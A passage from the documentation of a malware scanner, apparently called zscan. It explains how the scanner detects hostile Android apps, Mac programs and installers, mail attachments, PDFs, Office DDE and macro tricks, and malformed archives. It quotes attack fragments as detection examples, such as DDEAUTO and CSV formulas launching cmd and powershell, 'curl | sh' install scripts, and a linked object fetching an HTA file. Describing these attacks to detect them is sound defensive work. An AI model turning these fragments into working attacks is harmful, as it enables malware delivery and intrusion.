like any other files. On top of that zscan reads the app's manifest, which Android keeps in a binary
XML format, and says what the app asks to be allowed to do. With `-v` every APK gets an INFO line
such as `Android app com.example.notes (asks to: read contacts; use the camera)`.

Android banking trojans and spyware rely on the same few abilities: an **accessibility service**
(it sees the screen and taps for the user, so it can give itself every other permission), drawing
over other apps (fake login screens), reading text messages and notifications (one-time codes),
device administrator rights (it can't be uninstalled), and **no app icon**. These are the scam apps
sent around as "tax refund", "electricity bill" or "parcel" downloads. One ability alone is normal
for some apps: password managers fill in forms through accessibility, keyboards have no icon. So:

- An accessibility service, device administrator, notification reader, keyboard or default-SMS
  role alone: LOW.
- An accessibility service plus two or more of: reading text messages, drawing over other apps,
  device administrator, reading notifications, installing apps, redirecting calls, acting as a
  keyboard, becoming the default SMS app, switching off the lock screen: MED. With no app icon as
  well: HIGH.
- No app icon plus an accessibility service, device administrator, notification reader, text
  messages or the call log: MED.
- Asking to see incoming text messages before the messaging app (priority 999 and up): MED.

These count once together, at the strongest, so a manifest alone makes an app suspicious, never
malicious. Tricks that make analysis tools fail while Android still installs the app are MED: a
manifest stored with an invalid compression method or a broken header (SoumniBot, 2024), and two zip
entries with the same name (the "Master Key" bug). Apps protected by a commercial packer (Jiagu,
Bangcle, Legu and others: the real code is encrypted) are LOW, and apps carrying another APK or DEX
file in their assets are LOW, MED if they may also install apps; the carried app is checked in turn.
Android goes by attributes' resource ids rather than their names, and so does zscan, so blanked or
misleading attribute names don't hide anything.

### Mac programs (Mach-O)

Mac programs, libraries (`.dylib`), plug-ins (`.bundle`, Python `.so` files) and kernel extensions
are read with a small built-in Mach-O reader, thin or universal ("fat", one part per processor),
32- or 64-bit. With `-v` each one gets an INFO line such as
`Mac program (arm64, x86_64): signed by Developer ID Application: Example Ltd (ABCDE12345)
(certificate not checked), hardened runtime`.

Every program on a Mac with Apple silicon carries a code signature: at least an ad-hoc one made by
the linker, or one made with a developer's certificate. It holds a hash of each 4 KiB page of the
program, and zscan recomputes them:

- **Changed after it was signed** (MED): pages no longer match, so the program was patched,
  cracked or infected afterwards. Entitlements (the permissions it claims) that no longer match
  their hash are MED too.
- **Library added after the program was signed** (MED): a library load command that comes after
  the code signature. The linker always puts the signature last; tools that turn apps into cracked
  or trojanised copies append a command loading their own library, and this stays visible even
  when the copy is signed again.
- A damaged or cut-off signature, or code it does not cover, is LOW. These count once together.

Who signed a program is shown, but the certificate chain is not checked (that needs Apple's
certificates and, for revocation and notarisation, the network), so a signature never lowers
anything. A program that claims entitlements only Apple's own programs get (`com.apple.private.*`,
`com.apple.rootless.*`) without Apple's signature is MED: macOS refuses them unless its security
protections are turned off.

Other warning signs: loading a library from a temporary or shared folder (`/tmp`, `/Users/Shared`,
`/var/folders`) or a hidden one (MED; paths in a user's home folder are left alone, since
developers' tools live there), search paths (`LC_RPATH`, `DYLD_*_PATH`) there (LOW: build tools
sometimes leave their temporary folders behind), a program loader other than dyld (MED) or none
at all (LOW), writable and executable memory, an entry point outside the code, high-entropy
machine code (above 7.2, or 7.5 for ARM code, which is denser), and imports: `task_for_pid` with
memory writes and thread creation (process injection, MED; LOW for a program that says it is a
debugger), `NSCreateObjectFileImageFromMemory` with `NSLinkModule` (running code straight from
memory, MED), `AuthorizationExecuteWithPrivileges` (LOW), `ptrace` and the reverse-shell set (LOW,
and not for Go programs, whose runtime imports them all). Python programs frozen with PyInstaller
are unpacked as on Windows and Linux. App Store programs whose code is encrypted are reported as
not fully scanned.

### Mac installer packages and launch items

A Mac installer package (`.pkg`) is a xar archive: a compressed table of contents, then the
files. A component package holds `PackageInfo`, a bill of materials, a `Payload` (the files it
installs) and `Scripts` (`preinstall`, `postinstall` and their helpers, which the Installer runs as
root); a product package adds a `Distribution` file and holds one folder per component. zscan
reads the table of contents (refusing any with a DTD, so entity tricks can't blow it up), unpacks
`Payload` and `Scripts` (cpio archives, compressed with gzip or with Apple's chunked xz, "pbzx") in
memory, and scans every file inside as a member: `Tool.pkg!tool.pkg/Payload/Applications/Tool.app/Contents/MacOS/Tool`,
`Tool.pkg!tool.pkg/Scripts/postinstall`. The usual archive limits and zip-bomb checks apply, and
xar archives that aren't packages (`.xip`, for one) are unpacked the same way, and so are other cpio archives
(see below). Whatever has contents and isn't a folder or a link is scanned as a file, even if it is marked as a
device or as something unknown, because that is how other programs unpack it.

With `-v` the package gets an INFO line saying who signed it (shown, not verified) and which
scripts it runs as root. Warning signs of the package itself:

- **Installer JavaScript that runs programs** (`system.run` in the Distribution file, MED; HIGH
  when it runs a shell, `curl`, `osascript`, a decoder or `launchctl`). That code runs when the
  Installer checks whether the package can be installed, before you agree to anything; ordinary
  packages only use it to compare versions. Silver Sparrow worked this way.
- **An install script that downloads and runs code as root** (`curl ... | sh`, or a download saved
  and made executable, MED), or **runs commands it carries encoded** (base64 piped into a shell, MED).

Launch agents and daemons are how most Mac malware stays on a computer: a property list in
`~/Library/LaunchAgents`, `/Library/LaunchAgents` or `/Library/LaunchDaemons` makes macOS start a
program at every login or start-up. zscan reads them (XML or binary) wherever they turn up: on
disk, in a package's payload or in an archive, and with `--autoruns`. Warning signs:

- the program (or the script a shell runs) is in a temporary or shared folder (`/tmp`,
  `/var/folders`, `/Users/Shared`), in a hidden folder, or is hidden itself (MED). The hidden
  folders developer tools install into (`~/.nvm`, `~/.cargo`, `~/.local` and the like) are left
  alone;
- the job is a command written into the list (`sh -c "..."`, LOW), HIGH when it downloads or
  decodes code (`curl`, `base64 -d`, Python's `b64decode`, `/dev/tcp`);
- it sets `DYLD_INSERT_LIBRARIES`, loading a library into the program it starts (MED);
- it is named like Apple's own (`com.apple.*`) but starts a program from outside the folders macOS
  keeps its programs in (MED).

### Saved email

Most malware still arrives by mail, and a saved message carries its attachments inside it as base64
text, where no file check sees them. ZScan recognises saved mail by its content, whatever the file
is called:

- `.eml` files (what Outlook, Thunderbird, Apple Mail and webmail save), Apple Mail's `.emlx`, and
  mbox mailboxes (Thunderbird keeps each folder as one file, such as `Inbox`, with no extension; a
  patch made by `git format-patch` is one too, and is still read line by line);
- Outlook items (`.msg`): the message's properties in an OLE file, each attachment in a storage of
  its own;
- `winmail.dat` (TNEF), the bundle Outlook sends attachments in to other mail programs.

Each body and attachment becomes a member and gets every check a file on disk gets:
`invoice.eml!body.html`, `invoice.eml!Invoice.zip!Invoice.pdf.js`. A forwarded message, an Outlook
item attached to another, and an attached `winmail.dat` or `.msg` are opened in place, their parts
named after them (`invoice.eml!Fwd Invoice.eml/Invoice.zip`); a mailbox's messages are
`message-1/`, `message-2/` and so on. Parts without a file name get one (`part-1.png`). Nothing is
fetched: links and remote pictures are only read as text.

Warning signs of the message itself, which count once, at the strongest:

- an attachment that runs code when opened: a script (`.js`, `.vbs`, `.wsf`, `.ps1`, `.bat`...), a
  shortcut (`.lnk`), `.hta`, a Help file (`.chm`), `.scr`, `.cpl` or an Excel add-in (`.xll`): HIGH;
- a program or installer (`.exe`, `.msi`, `.jar`, `.apk`, `.dmg`, `.pkg`..., or a program under
  another name), a disk image (`.iso`, `.img`, `.vhd`), a OneNote notebook, or a shortcut,
  connection or settings file (`.url`, `.rdp`, `.reg`, `.inf`, `.library-ms`, `.iqy`...): MED;
- a web page (`.html`, `.svg`, `.mht`): LOW;
- files of the first two kinds inside an attached archive count the same, however deep
  (`Notice.zip > inner.zip > doc_notice.js`). Empty files are left out;
- an attachment locked with a password that the message gives ("Password: 4471", "the password
  for the zip is 4471", and the same in German, French, Spanish, Portuguese, Italian, Dutch,
  Polish, Russian, Turkish, Chinese, Japanese, Korean, Thai, Indonesian and Vietnamese): MED. The
  password is there so that mail filters can't look inside, not to keep the reader out, so ZScan
  opens the attachment with it and scans what is inside like any other attachment
  (`invoice.eml!docs.zip!invoice.js`). A password-protected archive that the password in the message
  doesn't open is MED all the same; a PDF or Office document that stays locked is not, since banks
  and payroll send those.

The sender, subject and number of attachments are noted as INFO. With `--no-unpack` a saved
message is read as plain text.

**Password-protected attachments.** ZScan opens zip archives encrypted the classic PKWARE way
("ZipCrypto", which Windows' own zip folders open, and so what mailed malware uses) or with WinZip's
AES (128, 192 and 256 bits, AE-1 and AE-2, as 7-Zip and WinZip write it), stored, deflated or
compressed with bzip2, also inside each other; PDFs, with the user or the owner password (see
"PDF files"); and Office documents (see "Encrypted Office documents"). Each password is tried as written and without a full stop or comma after it, in UTF-8
and the Windows and DOS code pages; up to 8 from one message, and those of a message it was
forwarded in. A password one message in a mailbox gives is not tried on another message's
attachments, nor on a file next to the message in an archive. A wrong password fails the zip's own
check, and a password counts as right only when the content then matches its checksum or
authentication code (for PDFs and Office documents, its own password check), so nothing is made of
a bank's "your password is your date of birth". What a
password opens is noted as INFO (`Opened with a password given in the message`).

Trying passwords is kept cheap: at most 32 MiB of encrypted zip data is decrypted for one file
(the classic method runs at about 3 MB a second in Python, AES at 9 to 11 MB a second, or about
90 with the `cryptography` package), and after 64 members that none of the passwords opens,
the rest are left locked. Checking a password of an AES-256 PDF takes a fifth of a second in plain
Python, so without the `cryptography` package only the first 4 passwords are tried on one.

### PDF files

A PDF attacks through what the reader does when the document asks it to: run its JavaScript (an
exploit that fills memory with shellcode, or a script that saves an attached program and opens
it), start a program through a launch action, or open a web page. ZScan reads the document's
objects itself, without a PDF library, and goes by the objects it finds rather than the
cross-reference table, which damaged and hostile files get wrong on purpose. It undoes the stream
compression (Flate, LZW, ASCII85, ASCIIHex and RunLength, with PNG and TIFF predictors), including
the object streams where a modern PDF keeps most of its objects, and looks at every action in the
file, wherever it sits. A string or stream that never ends doesn't hide the objects after it, and
objects tucked into another object's data are still read where the cross-reference table points
at them, as a PDF reader would.

What it takes out and scans like a file of its own:

- the document's JavaScript, every script in one `javascript.js` (with a comment saying where each
  came from and when it runs), including the scripts of XFA forms, so it also gets the checks for
  obfuscated scripts;
- attached files, under the names the document gives them (`report.pdf!invoice.exe`);
- the command line of a launch action that passes parameters (`launch-1.txt`);
- a program stored in the document's data where only an exploit would look for it
  (`object-12.exe`), and whatever follows the end of the document (`after-end-of-file.zip`).

Warning signs of the document itself:

- JavaScript that runs by itself (when the document or a page opens or closes, or before it is
  printed or saved): LOW; scripts that only run when a form field or link is used: INFO;
- a script with shellcode (64 or more `%u` escapes, or a NOP sled), a heap spray, or calls to Reader
  functions known from exploits (`Collab.getIcon`, `util.printf`, `media.newPlayer(null)`...): MED to
  HIGH; a script that saves an attached file (`exportDataObject`): LOW, HIGH when it opens it too;
- a launch action that starts a program, a command interpreter or a script, or passes parameters:
  HIGH; one that opens a file of an unknown kind: MED; a web page: LOW; another document: INFO;
- attached files are judged like mail attachments (see "Saved email"): a script or shortcut is HIGH,
  a program, disk image or OneNote notebook MED, also inside an attached archive. The files that
  Flash, video and 3D content use (players, their scripts) are judged by what they contain, not by
  their names;
- a program hidden in the document's data: HIGH; a program or archive after the end of the
  document: MED; other data after the end (1 KiB or more): INFO;
- opening a web page or sending the form as soon as the document opens: LOW; Flash or other rich
  media: LOW;
- PDF keywords written with `#xx` escapes (`/J#61vaScript`), which hide them from text searches: MED.

Encryption hides a document's scripts from text searches, and most encrypted PDFs open without a
password: the encryption only guards printing, copying or editing (with the owner password), so a
PDF reader opens them with the empty password. So does ZScan, and then checks them like any other
document. It handles every version of the standard encryption (RC4 from 40 to 128 bits, AES with
128 and 256 bits: revisions 2 to 6), documents that leave their strings, attached files or
metadata unencrypted, and documents whose owner password is empty. A document that needs a
password to open is opened with the password the message carrying it gives, as the user or the
owner password, when there is one (see "Saved email"). Otherwise it still gets the checks that
don't need its contents (launch actions, how many scripts there are and when they run), and its
scripts and attached files are listed as not scanned; so are those of documents encrypted with
certificates or another security handler.

ZScan decrypts in plain Python (8 to 11 MB a second, and at most 16 MiB of one document) or, when
the `cryptography` package is installed (`pip install -e '.[crypto]'`), many times faster and up to
256 MiB. To look for hidden programs it decrypts only the start of each stream, unless that start
looks like one.

With `--no-unpack` a PDF is read as plain bytes.

### Encrypted Office documents

A Word, Excel or PowerPoint file saved with a password is encrypted whole, macros and all, so no
check sees inside it. Excel opens a file encrypted with the password `VelvetSweatshop` without
asking for one, and exploit documents and malware droppers use that to get past mail filters;
others come with their password in the message that carries them. ZScan tries both, Excel's own
password first:

- Office 2007 and later (`.docx`, `.xlsx`, `.pptx` and their macro versions): the document's zip is
  decrypted (Agile encryption, as Office 2010 and later write it: AES with SHA-1 to SHA-512;
  Standard encryption, as Office 2007 and LibreOffice write it: AES with 128 to 256 bits) and scanned
  as the document itself (`invoice.xlsx!decrypted.xlsm!xl/vbaProject.bin!VBA/ThisWorkbook`). It
  doesn't count as a level of nesting, so a document in a zip in a message still has its macros
  opened;
- Excel 97-2003 (`.xls`, RC4 with an MD5 key or through CryptoAPI): the workbook's records are
  decrypted, so its Excel 4.0 macros and DDE links are checked as in any other workbook, and the decrypted
  records get the string checks (`budget.xls!Workbook (decrypted)`). Its VBA project is not
  encrypted and is checked either way. (Before, the sheet list of an encrypted workbook was read
  encrypted, and about one in 256 seemed to hold a hidden macro sheet.)

`VelvetSweatshop` on an Office 2007+ file is MED: Office doesn't encrypt those with it, so the
encryption is only there to keep scanners out. On an `.xls` it is INFO, because ordinary workbooks
are saved that way: LibreOffice does it to every `.xls` whose structure is protected with a
password. A document that opens with a password the message gives is noted as INFO (`Opened with a
password given in the message`) and makes the message MED (see "Saved email"). One that needs a
password ZScan doesn't have is INFO (`Password-protected Office document`) and listed as not fully
scanned, and so are Word and PowerPoint 97-2003 files, which are recognised as encrypted but not
decrypted, and documents protected with Rights Management.

Office's password check hashes the password 100,000 times, about a tenth of a second in Python. At
most 2 million rounds are spent on one document and 20 million on one file scanned (an archive full
of encrypted documents), and a document is decrypted only once a password passes the check: up to
16 MiB of it in plain Python, 256 MiB with the `cryptography` package. The encryption settings are
read with an XML parser, so settings hidden in comments, processing instructions or CDATA are no
settings, and a `>` inside a value doesn't end the element. Readers differ on settings written
twice (LibreOffice uses the last, wherever it is and whatever its namespace), so ZScan tries each
password key it finds, a certificate's being no password key, and decrypts with the settings that
make the document a zip: decoys don't stop the decryption.

### Embedded objects

Office documents carry other files, and other programs' data, as OLE objects. ZScan takes them out
and checks them, without opening or running anything. It looks in every storage of an OLE file (a
`.doc`'s `ObjectPool`, an `.xls`'s `MBD...` storages, the `oleObject1.bin` of a `.docx`, `.xlsx` or
`.pptx`, an OpenDocument file's `Object 1`), in the `ExOleObjStg` records of a `.ppt` (zlib-compressed
OLE files) and in the `\objdata` of an RTF document (an OLE 1.0 object written as hex).

- Packaged files ("OLE Package" objects): any file dragged into a document. Its icon shows a label
  of the sender's choosing, and double-clicking it opens the file, so a script, shortcut or program
  packaged this way is a long-standing malware trick. Each packaged file is scanned like any other
  (`slides.ppt!Object 1!invoice.js`). One that runs code when opened (a script, shortcut, HTA or
  Help file) or is a program or installer is HIGH (`Document carries a file that runs code`), a
  disk image, notebook or shortcut, connection or settings file MED, a web page LOW; the file's
  content counts as well as its names, so a program labelled `report.pdf` is caught. The label,
  the name the file is saved under when opened and the name it was packaged from are all looked at,
  and misleading names (`Invoice.pdf.js`, a space before the real extension, a right-to-left
  override) are flagged as in archives.
- Embedded documents (an Office 2007+ file in a `Package` stream, a PDF in `CONTENTS`) are scanned
  like attachments, so an embedded workbook's macros or remote template are found.
- Equation Editor objects (Microsoft Equation 3.0, an `Equation Native` stream). EQNEDT32.EXE copied
  parts of their MTEF data into fixed-size buffers, and the exploits behind CVE-2017-11882 and
  CVE-2018-0802 (an overlong font name) and CVE-2018-0798 (a matrix with more rows or columns than
  the Equation Editor allows) run the sender's code. Microsoft removed the program in 2018, but
  documents exploiting it, mostly RTF files and encrypted workbooks, are still among the most sent.
  ZScan follows the data record by record: a font name longer than Windows allows (31 bytes) is
  CRIT, and so is an oversized matrix after which the data stops being an equation; one that is
  otherwise well formed is HIGH. Equations without those shapes are INFO, and data in another
  format version (MathType's own objects) is left alone.

A packaged file is part of the document, so it is scanned at the document's depth: a script
packaged in a Word file in a zip attached to a message is still scanned. An OLE file, RTF document
or archive among a document's objects counts as a level of nesting, as in archives. At most 256
objects are looked at in one file. Outlook items (`.msg`) are left to the mail check, which takes
out the files packaged in them itself. With `--no-unpack`, the packaged files are not scanned, but
the findings on the document (a packaged script, an Equation Editor exploit) are still made.

### Linked objects

An OLE object can be linked instead of embedded: it keeps where its data comes from (a file or a
web address), and Office fetches it to update the object, often as the document opens. Some of the
most sent exploit documents work this way. CVE-2017-0199 documents link to a web address whose
server answers with an HTML application, which Windows runs. CVE-2017-8570 documents combine a link
to a scriptlet with a "new" moniker that runs it. CVE-2017-8759 documents use the SOAP moniker,
which builds and runs code from a description it downloads. A link to a share on another computer
(`\\server\share`) also makes Windows send that computer the user's sign-in hash.

ZScan reads the link of every object it finds (see "Embedded objects"), without fetching anything:
the monikers in the object's `\x01Ole` stream (MS-OLEDS 2.3.3; URL, file, composite and item
monikers, MS-OSHARED 2.3.7) and the source of an RTF document's OLE 1.0 links.

| The link points to | Finding |
|---|---|
| A web address (`http:`, `https:`, `ftp:`, `ms-word:` ...) or a file on another computer (a UNC or WebDAV path, `file://server/`) | HIGH: `Document fetches a remote object when opened` |
| A handler that runs code (`mhtml:`, `ms-msdt:`, `script:`, `javascript:` ...) | CRIT: `Document opens an exploit-style link when loaded`, as for Office 2007+ files |
| A SOAP, script or "new" moniker | CRIT: `OLE link exploit (CVE-2017-8759)`, `(CVE-2017-0199)` or `(CVE-2017-8570)` |
| A local file that runs code or is a program (`task.sct`, `update.exe`) | HIGH: `Document object is linked to a file that runs code` |
| More than 64 monikers in one link (no real link needs more; padding could hide where it leads) | MED: `Document object has a link too complex to read` |
| A moniker of a kind documents don't normally use | LOW |
| A local document (a chart linked to a workbook, say) | INFO |

The document names what it fetches (`invoice.rtf`: `Object 1: http://203.0.113.7/invoice.hta`),
even with `--no-unpack`, and so does the object inside it (`invoice.rtf!Object 1`). Office uses a
link's relative source when there is one, so both the relative and the absolute source are checked.
Several links in one document count once. When an RTF object's OLE file is damaged, the monikers
are found by their class IDs.

### DDE commands in Word documents

A Word field is an instruction Word evaluates to make text: a page number, today's date, an address
in a mail merge. A `DDE` or `DDEAUTO` field asks another program for data over Dynamic Data Exchange,
and when that program isn't running, Word offers to start it with the field's topic as its command
line. In 2017 that became a way to run commands from documents without macros:

    DDEAUTO c:\\windows\\system32\\cmd.exe "/k powershell ..."

A `DDEAUTO` field updates as the document opens; a `DDE` field when its fields are updated, or as the
document opens when the field or the whole document is marked to (`w:dirty`, `\flddirty`,
`w:updateFields`). In December 2017 Microsoft turned DDE off in Word (advisory ADV170021) unless a
registry setting, `AllowDDE`, turns it back on. A Word without that update shows two warnings, and
starts the program when the reader answers yes to them.

ZScan reads the fields where Word keeps them, and runs nothing:

- Word 2007 and later (`.docx`, `.docm`, `.dotx` ...): every part of the package whose content type
  is Word's, whatever its name (the main document, headers, footnotes, comments ...), and Word XML
  files (Word 2003 XML and flat packages). Instructions split across runs, comments, CDATA,
  character references, any namespace prefix and UTF-16 are read as Word reads them, and markup in
  other namespaces is skipped, as Word skips it;
- Word 97-2003 (`.doc`): the document's text, put together from its piece table as Word does (fast
  saves leave pieces out of order), in 8-bit and UTF-16 text;
- RTF: `{\field{\*\fldinst ...}}`, however many groups, control words, `\'41` and `\u` characters
  break the instruction up.

A field inside another's instruction stands for its value, as in Word: `QUOTE` fields are worked out
(their text, or the characters their codes stand for: `{QUOTE 99 109 100}` is `cmd`), others stand
for the result stored with them.

| The DDE field | Finding |
|---|---|
| Runs a command interpreter or script host (`cmd`, `powershell`, `mshta`, `regsvr32` ...) as its program or anywhere in its command line | CRIT: `Document runs a command through DDE` |
| Starts another program as the document opens | HIGH: `Document starts a program through DDE` |
| Starts another program when its fields are updated | MED: `Document starts a program through DDE` |
| Asks Office for data (`excel` with a workbook) | INFO: `Document has a DDE link to Office data` |

The finding shows the command as Word would run it, and says when it was built from other fields:
`DDEAUTO field (built from other fields): c:\windows\system32\cmd.exe /k calc.exe`. Several DDE
fields in one document count once.

Limits are reported, not silent, since something could be hidden past them. Fields nested too deep
(more than 32 levels), too long to work out within a limit no real document comes near, or too many
(more than 100,000) are MED: `Document has fields too complex to read`. Of an Office 2007+ file, at
most 64 MB of a part and 128 MB in all are read. A part past that made of padding (it packs better
than 200:1), or a file past that, is MED: `Document is padded past what can be checked`.

### DDE commands and old macros in Excel files

A formula in Excel can take its value from another program over Dynamic Data Exchange:
`=MT4|BID!EURUSD` asks the program `MT4` for an exchange rate. When that program isn't running, Excel
offers to start it, with the part after the bar as its command line, so this formula runs a command:

    =cmd|'/c powershell ...'!A1

It needs no macro, and not even a workbook, since Excel opens text files too. In 2022
[CSV files with a cell that starts WMIC](https://www.bleepingcomputer.com/news/security/malicious-csv-text-files-used-to-install-bazarbackdoor-malware/)
installed the BazarBackdoor malware; in 2018
[SYLK files with such a formula](https://isc.sans.edu/diary/23687) spread other malware. Excel warns
before it starts a program, and with [the updates of January 2022](https://support.microsoft.com/help/5010321)
Excel 2016 and later start none unless a setting in the Trust Center allows it.

ZScan reads these links wherever Excel or LibreOffice does, and runs nothing:

- `.xlsx`, `.xlsm` and `.xlsb`: the workbook's list of links to other files, and the formulas in its
  sheets and names. The parts are found by their content types and relationships, as Excel finds them,
  whatever they are called;
- `.xls`, back to Excel 5.0: the same list, also in workbooks embedded in other documents and in
  encrypted ones that open with Excel's built-in password;
- text files with a spreadsheet's name (`.csv`, `.tsv`, `.tab`, `.slk`, `.dif`, or a text named `.xls`):
  cell by cell as Excel reads them. A formula starts with `=`, `+`, `-` or `@` (or their full-width
  forms, which Excel takes in Chinese, Japanese and Korean); a cell in quotes can hold separators and
  line ends; [null characters are skipped](https://reversinglabs.com/blog/cvs-dde-exploits-and-obfuscation).
  Whether commas or semicolons separate the cells depends on the reader's Windows settings, so both
  ways are tried. A cell with an apostrophe or a tab in front of the `=`, as careful exports write
  it, is text;
- SYLK files whatever their name, Excel 2003 XML spreadsheets, and web pages named `.xls`;
- OpenDocument files: LibreOffice's way to write it, `=DDE("cmd";"/c ...";"A1")`, and the lists of
  links in spreadsheets and text documents.

| The link | Finding |
|---|---|
| Runs a command interpreter or script host (`cmd`, `powershell`, `wmic`, `rundll32` ...) as its program or anywhere in its command line. Excel reads only 8 characters of a program's name, so `rundll32xyz` is one too | CRIT: `Document runs a command through DDE` |
| Starts another program: the program has a path, or the command line has a switch, a program's name, a way out of the folder (`..\`), a web address or another computer's | HIGH: `Document starts a program through DDE` |
| Asks Office for data (`Excel` with a workbook) | INFO: `Document has a DDE link to Office data` |
| Asks another program for data, as price feeds and machine monitors do (`MT4`, `RSLinx`) | INFO: `Document has a DDE link to another program` |

The other way to run code without VBA is the macro language Excel had before it, that of Excel 4.0
(1992). Its macros are formulas in a "macro sheet", which can be hidden, and a name like `Auto_Open`
starts them as the workbook opens. Malware came back to it because many scanners only looked for VBA:
[Qakbot did in 2022](https://isc.sans.edu/diary/28476) with hidden macro sheets in `.xlsb` files, and
others with [macros in SYLK files](https://blog.nviso.eu/2019/06/25/malicious-sylk-files-with-ms-excel-4-0-macros/),
which are plain text. Excel can still run them, but current versions
[have them switched off](https://techcommunity.microsoft.com/t5/excel-blog/excel-4-0-xlm-macros-now-restricted-by-default-for-customer/ba-p/3057905)
unless the user or an administrator turns them on. ZScan finds the macro sheets in all these formats.
Findings about them count once, at the strongest:

| The workbook | Finding |
|---|---|
| Has a macro sheet | MED: `Workbook contains Excel 4.0 (XLM) macro sheets` |
| Hides it | HIGH: `Excel 4.0 macro sheet is hidden` |
| Has a name that starts macros by themselves (`Auto_Open`, `Auto_Activate`, `Auto_Close`, `Auto_Deactivate`, also with null characters in it or more after it, as in `Auto_Open_2`) | HIGH: `Excel 4.0 macros run when the workbook opens (Auto_Open)` or `closes` |
| Has macros that call `EXEC`, `CALL`, `REGISTER`, `URLDownloadToFile` and the like (read in `.xlsm` and SYLK files, see "Limits") | HIGH: `Excel 4.0 macros call programs, DLLs or downloads` |

No real file comes near the limits, so one that passes them is reported as MED: more than 300,000
formulas that could have a link in a text file (`Document has too many formulas to check them all`),
or more than 2 million records or 100,000 links in a workbook (`Document is padded past what can be
checked`).

### Pictures, sound, video and fonts

A picture is a handy place to hide a program: mail filters and people let pictures through, and a
picture with something added still opens as a picture. Current malware loaders download a
harmless-looking photo from a public site and decode their next stage from base64 text inside it.

ZScan recognises 40 kinds of picture, sound, video and font file by their content and works out
where each really ends: it follows a PNG's chunks to the last one, a JPEG's markers to its end
marker (stepping over the thumbnail inside), a GIF's blocks to its trailer, the boxes of an MP4,
MOV or HEIC file, the pages of an Ogg file, the tags of a Flash video, the size in a RIFF (WAV, AVI,
WebP) or font header, and so on. Phones store more after the picture (an HDR gain map, which is a
second JPEG, or the video of a motion photo); that is followed too.

What it takes out and scans like a file of its own:

- a program, archive, document or text after the real end (`photo.jpg!after-end-of-file.zip`);
  other leftovers, such as the extra data some phones and cameras write there, are left alone;
- a Windows program stored whole inside the file (`photo.png!program-at-4096.exe`);
- a program or archive written into it as base64 text, forwards or backwards, with or without line
  breaks (`photo.jpg!base64-at-2316.exe`).

Warning signs:

- a program or archive after the end of the picture, sound, video or font: MED;
- a Windows program stored inside it: MED;
- a program written into it as base64 text: HIGH; an archive: MED.

Several of these in one file count once. Media files are compressed by design, so they get no "Very
high file entropy" warning. The string checks still run on them, one level lower as on other binary
data, and so do the checks for shortcut, registry and WMI files, which Windows reads however they
start. MP3, FLAC, TIFF, Photoshop, DDS, MPEG and some other files don't say where they end, so in those only a
program stored whole inside, or written as base64 text, is found. With `--no-unpack` media files are
not looked into.

### Damaged and odd zip files

Office documents, Android and Java apps, browser extensions and ordinary archives are all zip files,
and programs differ on how much disorder they put up with in one. Python's own zip reader, which
ZScan used alone until version 0.47, gives up on a whole archive over one odd byte in the list of
files at its end (its directory), and other scanners do too. Attackers make use of that:

- documents damaged on purpose: Word offers to repair a file whose directory is missing or wrong, or
  that has something in front of it, and then shows it. Phishing mails have done this since 2024
  ([ANY.RUN](https://any.run/cybersecurity-blog/corrupted-files-attack/),
  [SANS](https://www.sans.edu/cyber-research/mimic-octopus-weaponizing-file-corruption-recoverability-bypass-antivirus-email-filtering));
- two archives joined into one file: 7-Zip shows the files of the first, Windows at times only those
  of the second ([BleepingComputer](https://www.bleepingcomputer.com/news/security/hackers-now-use-zip-file-concatenation-to-evade-detection/));
- Android apps whose directory and entry headers contradict each other: Android goes by the
  directory, many tools stop ([Unit 42](https://unit42.paloaltonetworks.com/apk-badpack-malware-tampered-headers/)).

ZScan goes by the directory where there is one, and by the headers in front of the entries where
there is none or it leaves files out. It unpacks each file to its real end, whatever sizes and
checksums the archive gives, and everything it finds gets the usual checks. What is wrong with the
structure is reported too:

| | Office file | Android app | Other zip file |
|---|---|---|---|
| Has to be repaired: no directory, or something in front | MED | LOW | INFO |
| Holds files that its directory leaves out | LOW | LOW | LOW |
| Anything else that keeps zip readers out: a zip version that doesn't exist, names that aren't valid text, junk after the directory, marks for encryption that isn't there, and so on | LOW | LOW | INFO |

An Office file whose last part is cut short is most likely a download that stopped, so it is LOW,
and reported as not fully scanned; blank lines in front (some web applications print them by
mistake) are LOW too. Files with a wrong size or checksum are listed as INFO. A zip archive that
stands behind something else (Chrome's `.crx` extensions, Java's `.jmod` modules, Python programs
packed as `.pyz`, a web page) is opened as well, and a script or page in front of it is scanned like
one of its files (`tool.pyz!in-front-of-the-archive`).

No archive can keep the reader busy for long: it goes through a file once, and unpacks at most 256 MiB to
find out where entries end that don't say so. (In versions 0.48 and 0.49 a file made for the purpose could
take more than an hour.)

### RAR files

ZScan reads the structure of RAR files itself, and reads it the way WinRAR does, because WinRAR unpacks
things that it doesn't show and that other programs don't find:

- **Hidden streams.** A RAR file can hold NTFS streams of its files. WinRAR doesn't list them, but writes
  them when it unpacks the file, and before version 7.13 it followed the `..\` steps in their names. Since
  2025 several groups have used that to drop shortcuts and programs into the Startup folder behind one
  harmless PDF (CVE-2025-8088,
  [TrendAI](https://www.trendaisecurity.com/en/resources-insights/trendai-security-blog/old-winrar-flaw-fuels-attacks-on-ukraine)).
  Such a name is CRIT. Every stream is scanned like a file (`cv.pdf:notes`), and a program in one is MED.
- **Two lists of files.** RAR 5 files can carry copies of their headers, to open faster. WinRAR goes by the
  copies and other programs by the headers. If they show different files, that is HIGH, and both are scanned.
  An archive made for it can have several such lists, or make WinRAR drop its list half-way, so that even
  WinRAR's own list and what it unpacks differ. ZScan scans all that WinRAR may show or unpack.
- **Files that are in no list.** RAR gives a folder no data. If one has some, WinRAR and the others pass over
  them in their lists, but when WinRAR unpacks the archive it looks for files in there. Any that it finds
  are HIGH, and are scanned.
- **Things that make other programs stop.** WinRAR reads on behind blocks that it doesn't know (LOW), behind
  headers with a wrong checksum, and in archives that stand behind something else or lack their beginning
  (INFO). It unpacks files that claim to be empty, or locked in a way that doesn't exist, or longer or
  shorter than they are, and those that follow a broken one in a solid archive. So does ZScan.

Only the first of these is known from attacks. The others turned up when ZScan was compared with RARLAB's
UnRAR on random archives.

Compressed files are unpacked by libarchive (see below), which gets a small plain archive made from them.
It can't read files packed by RAR 2 or older or with the dictionaries of over 4 GB that RAR 7 brought, nor any but
the first file of a solid archive in the format of RAR 4. Those are reported as not fully scanned, like
password-protected files, those that continue in another part of a multi-part archive, and those that build on a
broken one; their names are still checked. Files that aren't compressed are read without libarchive.
A password counts as a warning sign (MED), except in an archive that is only somewhere inside another file, such
as a disk image or one of git's pack files (INFO).

### Tar files

A tar archive is a row of headers and files, and each header says where the next one is, by the size and
the kind of its file. Programs don't agree on headers that are odd. So one archive can hold different files
for different programs, and its list can look harmless although something else is unpacked. ZScan goes every
